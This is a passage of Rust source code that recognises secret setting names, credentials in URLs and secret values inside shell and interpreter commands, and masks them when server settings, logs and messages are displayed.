//! What of a server's settings is a secret, and how the rest is shown.
//!
//! This is for what is only looked at: the list of servers, the settings document, events, logs, error texts. What the
//! user confirms before it is saved or started is shown without any mask, because a mask could cover the part that runs.
//! Here, too, showing a secret is the smaller harm, so in doubt a text is shown:
//!
//! * Plain data (the value of an option, a variable, an address) is hidden as a whole.
//! * What a shell or an interpreter reads (`sh -c "..."`, `node -e "..."`, an argument that reads like commands) goes
//!   through [`mask_code`]: a mask there stands for one inert word ([`inert_len`]), so it cannot cover a space, a quote or
//!   any sign with a meaning in code.
//! * The value of a setting that is itself a command (`--password-command`, `GIT_ASKPASS`) is code, never a secret.

use std::collections::HashMap;

use crate::config::{is_hidden_char, MASK};

/// Where an address stands: it decides how far a secret in it can reach.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Place {
    /// The text is one value, not split any further.
    Whole,
    /// A message: only shown, never run.
    Text,
}

// ------------------------------------------------------------------ names

/// `GH_PASS`, `ghPass`, `gh-pass` as `["GH", "PASS"]`.
fn words(name: &str) -> Vec<String> {
    let chars: Vec<char> = name.chars().collect();
    let mut out = vec![String::new()];
    for (i, &c) in chars.iter().enumerate() {
        if !c.is_alphanumeric() {
            out.push(String::new());
            continue;
        }
        let prev = i.checked_sub(1).map(|p| chars[p]);
        let next = chars.get(i + 1);
        // "apiKey", "APIKey"
        if c.is_ascii_uppercase() && prev.is_some_and(|p| p.is_ascii_lowercase() || p.is_ascii_digit() || (p.is_ascii_uppercase() && next.is_some_and(char::is_ascii_lowercase))) {
            out.push(String::new());
        }
        out.last_mut().expect("never empty").push(c.to_ascii_uppercase());
    }
    out.retain(|w| !w.is_empty());
    out
}

/// `name` with Turkish letters as plain ones ("ŞİFRE" is "SIFRE").
fn plain_letters(name: &str) -> String {
    let plain = |c| match c {
        'İ' => 'I',
        'ı' => 'i',
        'Ş' => 'S',
        'ş' => 's',
        'Ğ' => 'G',
        'ğ' => 'g',
        'Ü' => 'U',
        'ü' => 'u',
        'Ö' => 'O',
        'ö' => 'o',
        'Ç' => 'C',
        'ç' => 'c',
        c => c,
    };
    // (the marks of a letter written as two characters)
    name.chars().filter(|c| !('\u{300}'..='\u{36F}').contains(c)).map(plain).collect()
}

/// Whether the value of this setting is a command, so it runs: `--password-command`, `credential.helper`, `GIT_ASKPASS`.
fn names_command(name: &str) -> bool {
    const ENDS: [&str; 9] = ["COMMAND", "CMD", "HELPER", "EXEC", "SCRIPT", "HOOK", "PROGRAM", "ASKPASS", "EVAL"];
    let words = words(&plain_letters(name));
    let Some(last) = words.last().map(|w| w.trim_end_matches(|c: char| c.is_ascii_digit())) else { return false };
    let web_hook = last.ends_with("WEBHOOK") || (last == "HOOK" && words.len() > 1 && words[words.len() - 2] == "WEB");
    let one = last.strip_suffix('S').unwrap_or(last);
    !web_hook && ENDS.iter().any(|e| last.ends_with(e) || one.ends_with(e)) && !one.ends_with("WEBHOOK")
}

/// Names of settings, options, headers and address parameters whose value is a secret.
pub fn is_secret_name(name: &str) -> bool {
    const ANYWHERE: [&str; 18] = [
        "KEY", "TOKEN", "SECRET", "PASSWORD", "PASSWD", "PASSPHRASE", "PASSCODE", "AUTH", "CREDENTIAL", "COOKIE", "BEARER", "SIGNATURE", "WEBHOOK", "CONNECTIONSTRING", "PASSWORT", "MNEMONIC", "PAROLA", "SIFRE",
    ];
    if names_command(name) {
        return false;
    }
    let name = plain_letters(name);
    let name = name.as_str();
    // ordinary words with one of those inside
    const HARMLESS: [&str; 7] = ["KEYBOARD", "KEYWORD", "KEYNOTE", "KEYCLOAK", "MONKEY", "TURKEY", "TOKENIZER"];
    let words = words(name);
    let is = |w: &String, list: &[&str]| list.contains(&w.as_str());
    let counts = words.iter().any(|w| is(w, &["MAX", "MIN", "NUM", "LIMIT", "COUNT"]));
    let found = name.to_ascii_uppercase().split(|c: char| !c.is_alphanumeric()).any(|part| {
        let mut p = part.replace("AUTHORI", "AUTHI").replace("AUTHOR", "");
        if counts {
            p = p.replace("TOKENS", "");
        }
        for h in HARMLESS {
            p = p.replace(h, "");
        }
        ANYWHERE.iter().any(|w| p.contains(w)) || p.ends_with("URI")
    });
    if found || words.iter().any(|w| is(w, &["PAT", "PEM", "SIG", "JWT", "DSN", "CRED", "CREDS"])) || words.windows(2).any(|w| w[0] == "CONNECTION" && w[1] == "STRING") {
        return true;
    }
    // Words that say something else in the middle of a name ("SESSION_TIMEOUT", "PASS_THROUGH").
    let Some(last) = words.last().map(|w| w.trim_end_matches(|c: char| c.is_ascii_digit())) else { return false };
    let session_id = words.len() > 1 && last == "ID" && words[words.len() - 2] == "SESSION";
    session_id
        || matches!(last, "PW" | "PSW" | "PIN" | "OTP" | "SID" | "SESSION" | "SESSIONID")
        // "API_ANAHTARI"
        || last.starts_with("ANAHTAR")
        || (last.ends_with("PASS") && !last.ends_with("BYPASS") && !last.ends_with("COMPASS"))
        // "PWD" on its own is the working folder
        || (last.ends_with("PWD") && last != "OLDPWD" && (words.len() > 1 || last != "PWD"))
}

/// Address parameters that carry a secret under a short name (signed links, sign-in links), besides [`is_secret_name`].
fn is_secret_param(name: &str) -> bool {
    // an escaped name ("api%5Fkey") is not decoded: its value is hidden
    is_secret_name(name) || name.contains('%') || matches!(name.to_ascii_lowercase().as_str(), "pwd" | "code" | "access")
}

/// Whether the value of a command option (`--api-key`) is a secret. `--no-auth` takes none, and `--key-file` names a
/// file, which a reader should see.
fn is_secret_option(option: &str) -> bool {
    let w = words(option);
    let switch = w.first().is_some_and(|w| ["NO", "DISABLE", "ENABLE", "SKIP", "WITHOUT", "ALLOW"].contains(&w.as_str()));
    let other = w.last().is_some_and(|w| ["FILE", "PATH", "DIR", "TYPE", "MODE", "METHOD"].contains(&w.as_str()));
    !switch && !other && is_secret_name(option)
}

fn is_header_option(option: &str) -> bool {
    option == "-H" || words(option).last().is_some_and(|w| w == "HEADER" || w == "HEADERS")
}

fn is_name_char(c: char) -> bool {
    // (with the marks of a letter written as two characters)
    ((c.is_alphanumeric() || ('\u{300}'..='\u{36F}').contains(&c)) && !is_hidden_char(c)) || matches!(c, '_' | '-' | '.')
}

/// `name` in `name<sep>value`, when `text` starts like that; `sep` is one of `seps`.
fn leading_name<'a>(text: &'a str, seps: &[char]) -> Option<(&'a str, char, &'a str)> {
    let at = text.find(|c| !is_name_char(c)).filter(|&at| at > 0)?;
    let sep = text[at..].chars().next().filter(|c| seps.contains(c))?;
    Some((&text[..at], sep, &text[at + 1..]))
}

/// Whether `text` begins with an address (`https://`, `jdbc:postgresql://`).
fn starts_with_scheme(text: &str) -> bool {
    text.find("://").is_some_and(|i| i > 0 && text[..i].chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.' | ':')))
}

// ------------------------------------------------------------------ addresses

fn percent_decode(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        let hex = |i: usize| b.get(i).and_then(|c| (*c as char).to_digit(16));
        match (b[i], hex(i + 1), hex(i + 2)) {
            (b'%', Some(h), Some(l)) => {
                out.push((h * 16 + l) as u8);
                i += 3;
            }
            (c, ..) => {
                out.push(c);
                i += 1;
            }
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// Where the scheme that ends at `end` (the place of `://`) starts.
fn scheme_start(text: &str, end: usize) -> usize {
    text[..end].rfind(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.'))).map_or(0, |i| i + text[i..].chars().next().map_or(1, char::len_utf8))
}

/// `text` with every address in it masked, and `between` applied to what stands around the addresses.
fn map_addresses(text: &str, place: Place, depth: u8, between: &dyn Fn(&str) -> String) -> String {
    let mut out = String::with_capacity(text.len());
    let mut pos = 0;
    while let Some(i) = text[pos..].find("://").map(|i| pos + i) {
        let start = pos + scheme_start(&text[pos..], i - pos);
        out.push_str(&between(&text[pos..start]));
        out.push_str(&text[start..i + 3]);
        let (shown, used) = mask_address(&text[i + 3..], place, depth);
        out.push_str(&shown);
        pos = i + 3 + used;
    }
    out.push_str(&between(&text[pos..]));
    out
}

/// The parts of a path that look like a key, replaced by [`MASK`] (`/s/<token>/sse`). Many tool servers put it there.
fn mask_path(path: &str) -> String {
    let mut out = String::with_capacity(path.len());
    let mut before = "";
    for part in path.split_inclusive(['/', '\\']) {
        let segment = part.trim_end_matches(['/', '\\']);
        // (in a message a sign of the sentence may follow)
        let text = segment.trim_end_matches(|c: char| !(c.is_alphanumeric() || matches!(c, '-' | '_' | '=')));
        if inert_run(text, true) == text.len() && is_key_in_path(before, text) {
            out.push_str(MASK);
            out.push_str(&part[text.len()..]);
        } else {
            out.push_str(part);
        }
        before = segment;
    }
    out
}

/// Whether `segment` of a path is a key and not words. In doubt it is shown, unless the segment in front of it (`before`)
/// says that a key follows.
fn is_key_in_path(before: &str, segment: &str) -> bool {
    let plain = percent_decode(segment);
    // `repository@<commit>` pins a version
    if plain.split_once('@').is_some_and(|(name, commit)| !name.is_empty() && commit.len() == 40 && commit.chars().all(|c| c.is_ascii_hexdigit())) {
        return false;
    }
    // a UUID
    let hex = plain.chars().filter(|c| *c != '-');
    if hex.clone().count() >= 32 && hex.clone().all(|c| c.is_ascii_hexdigit()) {
        return true;
    }
    let digit = |w: &str| w.contains(|c: char| c.is_ascii_digit());
    let random = |w: &str| {
        let letters: Vec<char> = w.chars().collect();
        // "DesktopCommander" changes between small and capital letters only where a word starts
        let changes = letters.windows(2).filter(|l| l[0].is_alphabetic() && l[1].is_alphabetic() && l[0].is_uppercase() != l[1].is_uppercase()).count();
        letters.len() >= 32 || (letters.len() >= 16 && letters.iter().any(|c| c.is_alphabetic()) && (digit(w) || changes * 3 >= letters.len()))
    };
    if plain.split(|c: char| !c.is_alphanumeric()).any(random) {
        return true;
    }
    (before == "s" || is_secret_name(before)) && plain.chars().filter(|c| c.is_alphanumeric()).count() >= 6 && digit(&plain)
}

/// [`mask_nested`] for a path: its own parts are masked too.
fn mask_nested_path(path: &str, place: Place, depth: u8) -> String {
    if depth < 4 && path.contains("://") {
        return map_addresses(path, place, depth + 1, &mask_path);
    }
    let shown = mask_nested(path, place, depth);
    if shown == path { mask_path(path) } else { shown }
}

/// An address inside a value (`?next=https://user:pw@host`), also one that is escaped.
fn mask_nested(text: &str, place: Place, depth: u8) -> String {
    if depth >= 4 {
        return if text.contains("://") { MASK.to_string() } else { text.to_string() };
    }
    if text.contains("://") {
        return map_addresses(text, place, depth + 1, &str::to_string);
    }
    let mut plain = text.to_string();
    for _ in 0..3 {
        if plain.contains("://") {
            break;
        }
        plain = percent_decode(&plain);
    }
    if plain.contains("://") && map_addresses(&plain, Place::Whole, depth + 1, &str::to_string) != plain {
        MASK.to_string()
    } else {
        text.to_string()
    }
}

/// How much of `text` belongs to the address it starts with.
fn address_len(text: &str, place: Place) -> usize {
    let mut len = text.len();
    if place != Place::Whole {
        len = text.find(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '`' | '<' | '>')).unwrap_or(len);
    }
    // a list of addresses
    for (i, _) in text[..len].match_indices("://") {
        let start = scheme_start(text, i);
        if text[..start].ends_with(|c: char| c == ',' || c.is_whitespace()) {
            return start;
        }
    }
    len
}

/// What follows `://`: the user name and password, and the values of secret parameters, replaced by [`MASK`]. Also says
/// how much of `text` was the address.
fn mask_address(text: &str, place: Place, depth: u8) -> (String, usize) {
    let used = address_len(text, place);
    let s = &text[..used];
    let named = |rest: &str| {
        let n = rest.find(|c: char| !(is_name_char(c) || matches!(c, '%' | '[' | ']' | '~' | '$'))).unwrap_or(rest.len());
        n > 0 && rest[n..].starts_with('=')
    };
    let mut end = s.find(['/', '\\', '?', '#']).unwrap_or(s.len());
    // A password with one of these signs in it: what looks like the port is no number.
    let port = s[..end].rsplit_once(':').map_or("", |(_, p)| p);
    let odd_port = !port.is_empty() && !port.chars().all(|c| c.is_ascii_digit()) && !port.ends_with('}') && !s.starts_with('[');
    if !s[..end].contains('@') && odd_port {
        if let Some(at) = s[end..].find('@').map(|i| end + i) {
            end = s[at..].find(['/', '\\', '?', '#']).map_or(s.len(), |i| at + i);
        }
    }
    // "sqlserver://h;user=a;password=x": parameters right behind the host
    let host = s[..end].rfind('@').map_or(0, |i| i + 1);
    end = s[host..end].match_indices(';').map(|(i, _)| host + i).find(|i| named(&s[i + 1..])).unwrap_or(end);
    let mut out = match s[..end].rsplit_once('@') {
        Some((_, host)) => format!("{MASK}@{host}"),
        None => s[..end].to_string(),
    };
    let tail = &s[end..];
    let (mut start, mut in_query, mut is_param) = (0, false, false);
    for (i, c) in tail.char_indices() {
        let splits = match c {
            '#' => true,
            '?' => !in_query || named(&tail[i + 1..]),
            '&' => in_query || named(&tail[i + 1..]),
            ';' => place != Place::Whole || named(&tail[i + 1..]),
            _ => false,
        };
        if splits {
            out.push_str(&mask_param(&tail[start..i], is_param, in_query, place, depth));
            out.push(c);
            (start, is_param) = (i + 1, true);
            in_query |= matches!(c, '?' | '#');
        }
    }
    out.push_str(&mask_param(&tail[start..], is_param, in_query, place, depth));
    (out, used)
}

/// One piece of an address after the host: `name=value`, or a path.
fn mask_param(part: &str, is_param: bool, in_query: bool, place: Place, depth: u8) -> String {
    let Some((name, value)) = part.split_once('=').filter(|_| is_param) else {
        return if in_query { mask_nested(part, place, depth) } else { mask_nested_path(part, place, depth) };
    };
    // "/a;token=x/b": the path goes on
    let mut len = if in_query { value.len() } else { value.find('/').unwrap_or(value.len()) };
    if place != Place::Whole {
        len = without_closing(&value[..len]).len();
    }
    let (value, rest) = value.split_at(len);
    let rest = if in_query { rest.to_string() } else { mask_nested_path(rest, place, depth) };
    if is_secret_param(name) && !value.is_empty() {
        format!("{name}={MASK}{rest}")
    } else {
        format!("{name}={}{rest}", mask_nested(value, place, depth))
    }
}

/// `value` up to a bracket that was opened before it: "(see https://h/?token=x)".
fn without_closing(value: &str) -> &str {
    let end = [('(', ')'), ('{', '}'), ('[', ']')].iter().filter(|(open, _)| !value.contains(*open)).filter_map(|(_, close)| value.find(*close)).min();
    &value[..end.unwrap_or(value.len())]
}

/// An address for display: a user name with its password, the values of secret parameters (`?api_key=...`,
/// `;token=...`) and the parts of the path that look like a key are replaced by [`MASK`], also in an address inside the
/// address.
pub fn mask_url(url: &str) -> String {
    if starts_with_scheme(url) {
        return map_addresses(url, Place::Whole, 0, &str::to_string);
    }
    let (shown, used) = mask_address(url, Place::Whole, 0);
    shown + &map_addresses(&url[used..], Place::Whole, 0, &str::to_string)
}

/// A text for display, with the addresses in it masked (see [`mask_url`]). An address ends at a space or a quote.
pub fn mask_urls_in(text: &str) -> String {
    map_addresses(text, Place::Text, 0, &str::to_string)
}

// ------------------------------------------------------------------ texts

/// A message of a server, or a setting, for display: the addresses in it, `NAME=value` and `"name": "value"` with a
/// secret name, and sign-in headers are masked.
pub fn mask_text(text: &str) -> String {
    map_addresses(text, Place::Text, 0, &mask_pairs)
}

fn mask_pairs(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut i = 0;
    while let Some(c) = text[i..].chars().next() {
        if !is_name_char(c) {
            out.push(c);
            i += c.len_utf8();
            continue;
        }
        let end = text[i..].find(|c| !is_name_char(c)).map_or(text.len(), |n| i + n);
        out.push_str(&text[i..end]);
        let after = &text[end..];
        match secret_after(&text[..i], &text[i..end], after) {
            Some((skip, len)) if len > 0 => {
                out.push_str(&after[..skip]);
                out.push_str(MASK);
                i = end + skip + len;
            }
            _ => i = end,
        }
    }
    out
}

/// Where the secret that belongs to `name` stands in `after`: how much to skip, and its length.
fn secret_after(before: &str, name: &str, after: &str) -> Option<(usize, usize)> {
    let secret = |n: &str| if n.starts_with('-') { is_secret_option(n) } else { is_secret_name(n) };
    let at = |rest: &str| after.len() - rest.len();
    // a quoted value is hidden up to its closing quote
    let value = |v: &str| match v.chars().next() {
        Some(q @ ('"' | '\'')) => (at(v) + 1, quoted_len(&v[1..], q)),
        _ => (at(v), word_len(v)),
    };
    // "name": "value", also inside a quoted JSON text
    for q in ["\\\"", "\"", "'"] {
        if !before.ends_with(q) {
            continue;
        }
        let Some(v) = after.strip_prefix(q).and_then(|r| r.trim_start().strip_prefix(':')).map(str::trim_start) else { break };
        if !is_secret_name(name) || v.starts_with('{') {
            return None;
        }
        return Some(match v.strip_prefix(q) {
            Some(inner) if q.len() == 1 => (at(inner), quoted_len(inner, q.chars().next()?)),
            Some(inner) => (at(inner), inner.find(q).unwrap_or(inner.len())),
            None if v.starts_with('[') => (at(v), v.find(']').map_or(v.len(), |i| i + 1)),
            None => (at(v), v.find(|c: char| c.is_whitespace() || matches!(c, ',' | '}' | ']')).unwrap_or(v.len())),
        });
    }
    // ("pyjwt==2.0" is a version)
    if let Some(v) = after.strip_prefix('=').filter(|v| !v.starts_with('=') && secret(name)) {
        return Some(value(v));
    }
    let quote = before.chars().next_back().filter(|c| matches!(c, '"' | '\''));
    if let Some(v) = after.strip_prefix(':').filter(|_| secret(name)) {
        let header = quote.is_some() || name.contains('-') || ["authorization", "cookie"].contains(&name.to_ascii_lowercase().as_str());
        let v = v.trim_start_matches(' ');
        if !header || v.is_empty() || v.starts_with("//") {
            return None;
        }
        return Some(match quote {
            Some(q) => (at(v), quoted_len(v, q)),
            None => (at(v), v.find(['\n', '"', '\'']).unwrap_or(v.len())),
        });
    }
    if name.eq_ignore_ascii_case("bearer") && after.starts_with(' ') {
        let v = after.trim_start_matches(' ');
        let len = word_len(v);
        return (len >= 16 || (len >= 6 && v[..len].contains(|c: char| c.is_ascii_digit()))).then(|| (at(v), len));
    }
    None
}

fn quoted_len(text: &str, quote: char) -> usize {
    let mut escaped = false;
    for (i, c) in text.char_indices() {
        if c == quote && !escaped {
            return i;
        }
        escaped = c == '\\' && !escaped;
    }
    text.len()
}

fn word_len(text: &str) -> usize {
    let end = text.find(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '`' | '<' | '>' | ';' | '|' | '&')).unwrap_or(text.len());
    without_closing(&text[..end]).trim_end_matches(',').len()
}

// ------------------------------------------------------------------ code

/// What an unquoted word means to the program that reads a text as code. A quoted one is a text to all of them.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
struct Code {
    /// `TOKEN=word` sets a text. (In most languages, and in PowerShell, the word is evaluated.)
    assign: bool,
    /// `--token word` is an option with its value.
    options: bool,
    /// `%41` is only text. (`cmd` and PowerShell give `%` a meaning.)
    percent: bool,
}

const SH: Code = Code { assign: true, options: true, percent: true };
const CMD: Code = Code { assign: true, options: true, percent: false };
const POWERSHELL: Code = Code { assign: false, options: true, percent: false };
const LANGUAGE: Code = Code { assign: false, options: false, percent: true };

impl Code {
    /// Read by both, one after the other.
    fn and(self, o: Option<Code>) -> Code {
        o.map_or(self, |o| Code { assign: self.assign && o.assign, options: self.options && o.options, percent: self.percent && o.percent })
    }
}

/// How far `text` goes on without any sign that means something in code.
fn inert_run(text: &str, percent: bool) -> usize {
    let mut it = text.char_indices();
    while let Some((i, c)) = it.next() {
        let hex = |n: usize| text.as_bytes().get(i + n).is_some_and(u8::is_ascii_hexdigit);
        if c == '%' && percent && hex(1) && hex(2) {
            it.nth(1);
        } else if !((c.is_alphanumeric() && !is_hidden_char(c)) || matches!(c, '_' | '-' | '+' | '/' | '=' | '.' | ':' | '@')) {
            return i;
        }
    }
    text.len()
}

/// The length of the inert word `text` starts with: what a mask may hide in code. 0 when there is none, or when it could
/// be a file or an option.
fn inert_len(text: &str, percent: bool) -> usize {
    if text.starts_with(|c: char| c.is_alphanumeric() || matches!(c, '_' | '+' | '%')) {
        inert_run(text, percent)
    } else {
        0
    }
}

fn is_inert(text: &str, percent: bool) -> bool {
    !text.is_empty() && inert_len(text, percent) == text.len()
}

/// "Bearer " and the like in front of the secret of a sign-in header.
fn scheme_len(text: &str) -> usize {
    ["bearer ", "basic ", "token "].iter().find(|s| text.get(..s.len()).is_some_and(|t| t.eq_ignore_ascii_case(s))).map_or(0, |s| s.len())
}

/// How often each word stands in `text`, in small letters.
fn count_words(text: &str) -> HashMap<String, usize> {
    let mut out = HashMap::new();
    for w in text.split(|c: char| !(c.is_alphanumeric() || c == '_')).filter(|w| !w.is_empty()) {
        *out.entry(w.to_lowercase()).or_default() += 1;
    }
    out
}

/// Programs that start the program named by their first plain argument and pass over an option they do not know, so the
/// word behind such an option may be that program.
const LAUNCHERS: [&str; 9] = ["npx", "npm", "pnpm", "pnpx", "yarn", "bunx", "bun", "corepack", "ni"];
/// Sub-commands between a launcher and the program.
const LAUNCHER_COMMANDS: [&str; 5] = ["run", "exec", "dlx", "x", "start"];
/// The other ones that run a program for you.
const WRAPPERS: [&str; 13] = ["env", "sudo", "doas", "nice", "nohup", "time", "timeout", "exec", "command", "builtin", "xargs", "cross-env", "dotenv"];
/// Options of the launchers whose value is the next word.
const LAUNCHER_VALUES: [&str; 8] = ["-p", "--package", "--registry", "--cache", "--userconfig", "--prefix", "-C", "--cwd"];

/// Whether the next plain word behind `words` is a program to run.
fn runs_next<'a>(words: impl Iterator<Item = &'a str>) -> bool {
    let (mut skip, mut launcher) = (false, false);
    for w in words {
        let w = w.trim_matches(['"', '\'']);
        if std::mem::take(&mut skip) || (leading_name(w, &['=']).is_some() && !w.starts_with('-')) {
            continue;
        }
        if w.starts_with('-') {
            skip = LAUNCHER_VALUES.contains(&w);
            continue;
        }
        let p = program(w);
        let command = launcher && LAUNCHER_COMMANDS.contains(&p.as_str());
        launcher = LAUNCHERS.contains(&p.as_str());
        if !launcher && !command && !WRAPPERS.contains(&p.as_str()) {
            return false;
        }
    }
    true
}

/// Whether the word behind the end of this piece of shell code is a program to run.
fn runs_next_in_code(before: &str) -> bool {
    // (a very long command is not looked through for every option in it)
    let near = (before.len().saturating_sub(2048)..=before.len()).find(|&i| before.is_char_boundary(i)).unwrap_or(0);
    let start = match before[near..].rfind([';', '|', '&', '(', ')', '{', '`', '\n', '\r']) {
        Some(i) => near + i + 1,
        None if near > 0 => return true,
        None => 0,
    };
    let command = &before[start..];
    let words: Vec<&str> = command.split_whitespace().collect();
    let last = words.iter().rposition(|w| LAUNCHERS.contains(&program(w.trim_matches(['"', '\''])).as_str()));
    runs_next(words.iter().copied()) || last.is_some_and(|i| runs_next(words[i..].iter().copied()))
}

/// Code for display. Hidden are inert words that stand where a secret does; everything else is shown as it runs.
fn mask_code(text: &str, code: Code) -> String {
    let counts = count_words(text);
    let mut out = String::with_capacity(text.len());
    let (mut i, mut address_end) = (0, 0);
    // where the path of the address goes on; none for an address that may be the name of a program
    let mut path_end = 0;
    while let Some(c) = text[i..].chars().next() {
        let rest = &text[i..];
        if let Some(address) = rest.strip_prefix("://") {
            out.push_str("://");
            i += 3;
            address_end = i + address.find(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '`' | '<' | '>')).unwrap_or(address.len());
            let run = inert_run(address, code.percent);
            let host = address[..run].find('/').unwrap_or(run);
            let start = scheme_start(text, i - 3);
            // (as the first word of a command it is the name of a program)
            let program = code.options && (start == 0 || text[..start].ends_with(|c: char| c.is_whitespace() || ";|&(".contains(c))) && runs_next_in_code(&text[..start]);
            if let Some(at) = address[..host].rfind('@').filter(|&at| at > 0 && !program) {
                out.push_str(MASK);
                i += at;
            }
            path_end = if program { 0 } else { text[i..address_end].find(['?', '#']).map_or(address_end, |n| i + n) };
        } else if let Some(len) = key_in_code_path(&text[..i], &text[i..path_end.max(i)], &text[path_end.max(i)..], code) {
            out.push_str(MASK);
            i += len;
        } else if is_name_char(c) {
            let end = rest.find(|c| !is_name_char(c)).map_or(text.len(), |n| i + n);
            out.push_str(&text[i..end]);
            let after = &text[end..];
            let secret = secret_in_code(&text[..i], &text[i..end], after, i < address_end, code, &counts);
            i = end;
            if let Some((skip, len)) = secret.filter(|&(_, len)| len > 0) {
                out.push_str(&after[..skip]);
                out.push_str(MASK);
                i += skip + len;
            }
        } else {
            out.push(c);
            i += c.len_utf8();
        }
    }
    out
}

/// The length of the key that `path`, the rest of the path of an address in code, starts with. Only a whole part of the
/// path that is one inert word is one.
fn key_in_code_path(before: &str, path: &str, after: &str, code: Code) -> Option<usize> {
    let front = before.strip_suffix('/').filter(|f| !path.is_empty() && !f.ends_with('/'))?;
    let len = path.find('/').unwrap_or(path.len());
    let run = inert_run(&path[..len], code.percent);
    let ends = path[run..].chars().next().or_else(|| after.chars().next()).is_none_or(|c| c.is_whitespace() || "/;&|<>\"')?#".contains(c));
    (run > 0 && ends && is_key_in_path(front.rsplit('/').next().unwrap_or(""), &path[..run])).then_some(run)
}

/// [`secret_after`] for code: the place of the inert word in `after` that is the value of `name`.
fn secret_in_code(before: &str, name: &str, after: &str, in_address: bool, code: Code, counts: &HashMap<String, usize>) -> Option<(usize, usize)> {
    let at = |rest: &str| after.len() - rest.len();
    let bare = |v: &str| {
        let len = inert_len(v, code.percent);
        let ends = v[len..].chars().next().is_none_or(|c| c.is_whitespace() || matches!(c, ';' | '&' | '|' | '<' | '>' | '"' | '\'' | ')') || (c == '#' && in_address));
        ends.then(|| (at(v), len))
    };
    let within = |v: &str, quote: &str| {
        let v = v.strip_prefix(quote)?;
        let v = &v[scheme_len(v)..];
        let len = inert_len(v, code.percent);
        v[len..].starts_with(quote).then(|| (at(v), len))
    };
    let quoted = |v: &str| within(v, "\"").or_else(|| within(v, "'"));
    if in_address && before.ends_with(['?', '&', '#', ';']) && is_secret_param(name) {
        return bare(after.strip_prefix('=')?);
    }
    if name.eq_ignore_ascii_case("bearer") && after.starts_with(' ') && (code.options || before.ends_with(['"', '\''])) {
        let v = after.trim_start_matches(' ');
        return bare(v).filter(|&(_, len)| len >= 16 || (len >= 6 && v[..len].contains(|c: char| c.is_ascii_digit())));
    }
    let option = name.starts_with('-');
    if !(if option { is_secret_option(name) } else { is_secret_name(name) }) {
        return None;
    }
    // A value that is used again under its name may run there: `TOKEN=x; $TOKEN`.
    let word = name.rsplit(['-', '.']).next().unwrap_or(name).to_lowercase();
    let once = option || counts.get(&word).is_none_or(|&n| n < 2);
    // "name": "value", "name" => "value", also inside a quoted text
    for q in ["\\\"", "\"", "'"] {
        if let Some(v) = after.strip_prefix(q).filter(|_| before.ends_with(q)) {
            let v = v.trim_start_matches(' ');
            let v = v.strip_prefix(':').or_else(|| v.strip_prefix("=>"))?.trim_start_matches(' ');
            return if once { within(v, q).or_else(|| quoted(v)) } else { None };
        }
    }
    if let Some(v) = after.strip_prefix('=').filter(|v| !v.starts_with('=')) {
        return if !once { None } else { quoted(v).or_else(|| bare(v).filter(|_| if option { code.options } else { code.assign })) };
    }
    if !code.assign {
        // name = "value"
        if let Some(v) = after.trim_start_matches(' ').strip_prefix('=').filter(|_| once) {
            return quoted(v.trim_start_matches(' '));
        }
    }
    if let Some(v) = after.strip_prefix(':') {
        let header = name.contains('-') || ["authorization", "cookie"].contains(&name.to_ascii_lowercase().as_str());
        let v = v.trim_start_matches(' ');
        let read = header && !v.starts_with("//") && (code.options || before.ends_with(['"', '\'']));
        return if read { bare(&v[scheme_len(v)..]) } else { None };
    }
    if option && code.options && after.starts_with([' ', '\t']) {
        // (not over the end of the line: a new command starts there)
        let v = after.trim_start_matches([' ', '\t']);
        return if looks_like_option(v) || runs_next_in_code(before) { None } else { quoted(v).or_else(|| bare(v)) };
    }
    None
}

// ------------------------------------------------------------------ arguments

/// `--name` or `-n`, with or without a value behind `=`.
fn looks_like_option(arg: &str) -> bool {
    let name = arg.trim_start_matches('-');
    let end = name.find(|c| !is_name_char(c)).unwrap_or(name.len());
    name.len() < arg.len() && name.starts_with(|c: char| c.is_alphabetic()) && (end == name.len() || name[end..].starts_with(['=', ':']))
}

/// An option whose value is the next argument.
fn takes_next(arg: &str) -> bool {
    looks_like_option(arg) && !arg.contains(['=', ':'])
}

/// The name of a program: no folder, ending, version or image tag.
fn program(path: &str) -> String {
    let base = path.rsplit(['/', '\\']).next().unwrap_or(path).to_ascii_lowercase();
    let base = base.split([':', '@']).next().unwrap_or_default();
    let base = [".exe", ".cmd", ".bat"].iter().find_map(|e| base.strip_suffix(e)).unwrap_or(base);
    base.trim_end_matches(|c: char| c.is_ascii_digit() || matches!(c, '.' | '-')).to_string()
}

fn has_shell_sign(s: &str) -> bool {
    s.contains([';', '|', '&', '<', '>', '`', '\n']) || s.contains("$(") || s.contains("${")
}

/// Programs that read an argument as code.
#[derive(Clone, Copy)]
enum Reader {
    Shell,
    Cmd,
    PowerShell,
    /// `env -S "..."`
    Env,
    /// Every argument is code.
    All(Code),
    /// The code follows an option with one of these letters.
    Letters(&'static str),
}

fn reader(program: &str) -> Option<Reader> {
    Some(match program {
        "sh" | "bash" | "zsh" | "dash" | "ash" | "ksh" | "mksh" | "fish" | "csh" | "tcsh" | "busybox" => Reader::Shell,
        "cmd" => Reader::Cmd,
        "powershell" | "pwsh" => Reader::PowerShell,
        "env" => Reader::Env,
        "ssh" | "watch" | "parallel" | "concurrently" | "wsl" | "find" | "xargs" | "eval" => Reader::All(SH),
        "awk" | "gawk" | "mawk" | "sed" | "jq" | "sqlite" => Reader::All(LANGUAGE),
        "node" | "nodejs" | "bun" | "tsx" | "ts-node" | "electron" | "deno" => Reader::Letters("ep"),
        "python" | "pythonw" | "pypy" | "py" | "ipython" | "psql" => Reader::Letters("c"),
        "php" => Reader::Letters("rBRE"),
        "perl" | "ruby" | "lua" | "luajit" | "r" | "rscript" | "julia" | "elixir" | "iex" | "erl" | "osascript" | "groovy" | "scala" | "kotlin" | "swift" | "ghc" | "runghc" | "mysql" | "mariadb" => Reader::Letters("eE"),
        _ => return None,
    })
}

impl Reader {
    /// Whether code starts with this argument or right behind it, and how it is read.
    fn starts(self, arg: &str) -> Option<Code> {
        let long = |names: &[&str]| arg.strip_prefix("--").is_some_and(|a| names.contains(&a.split('=').next().unwrap_or_default()));
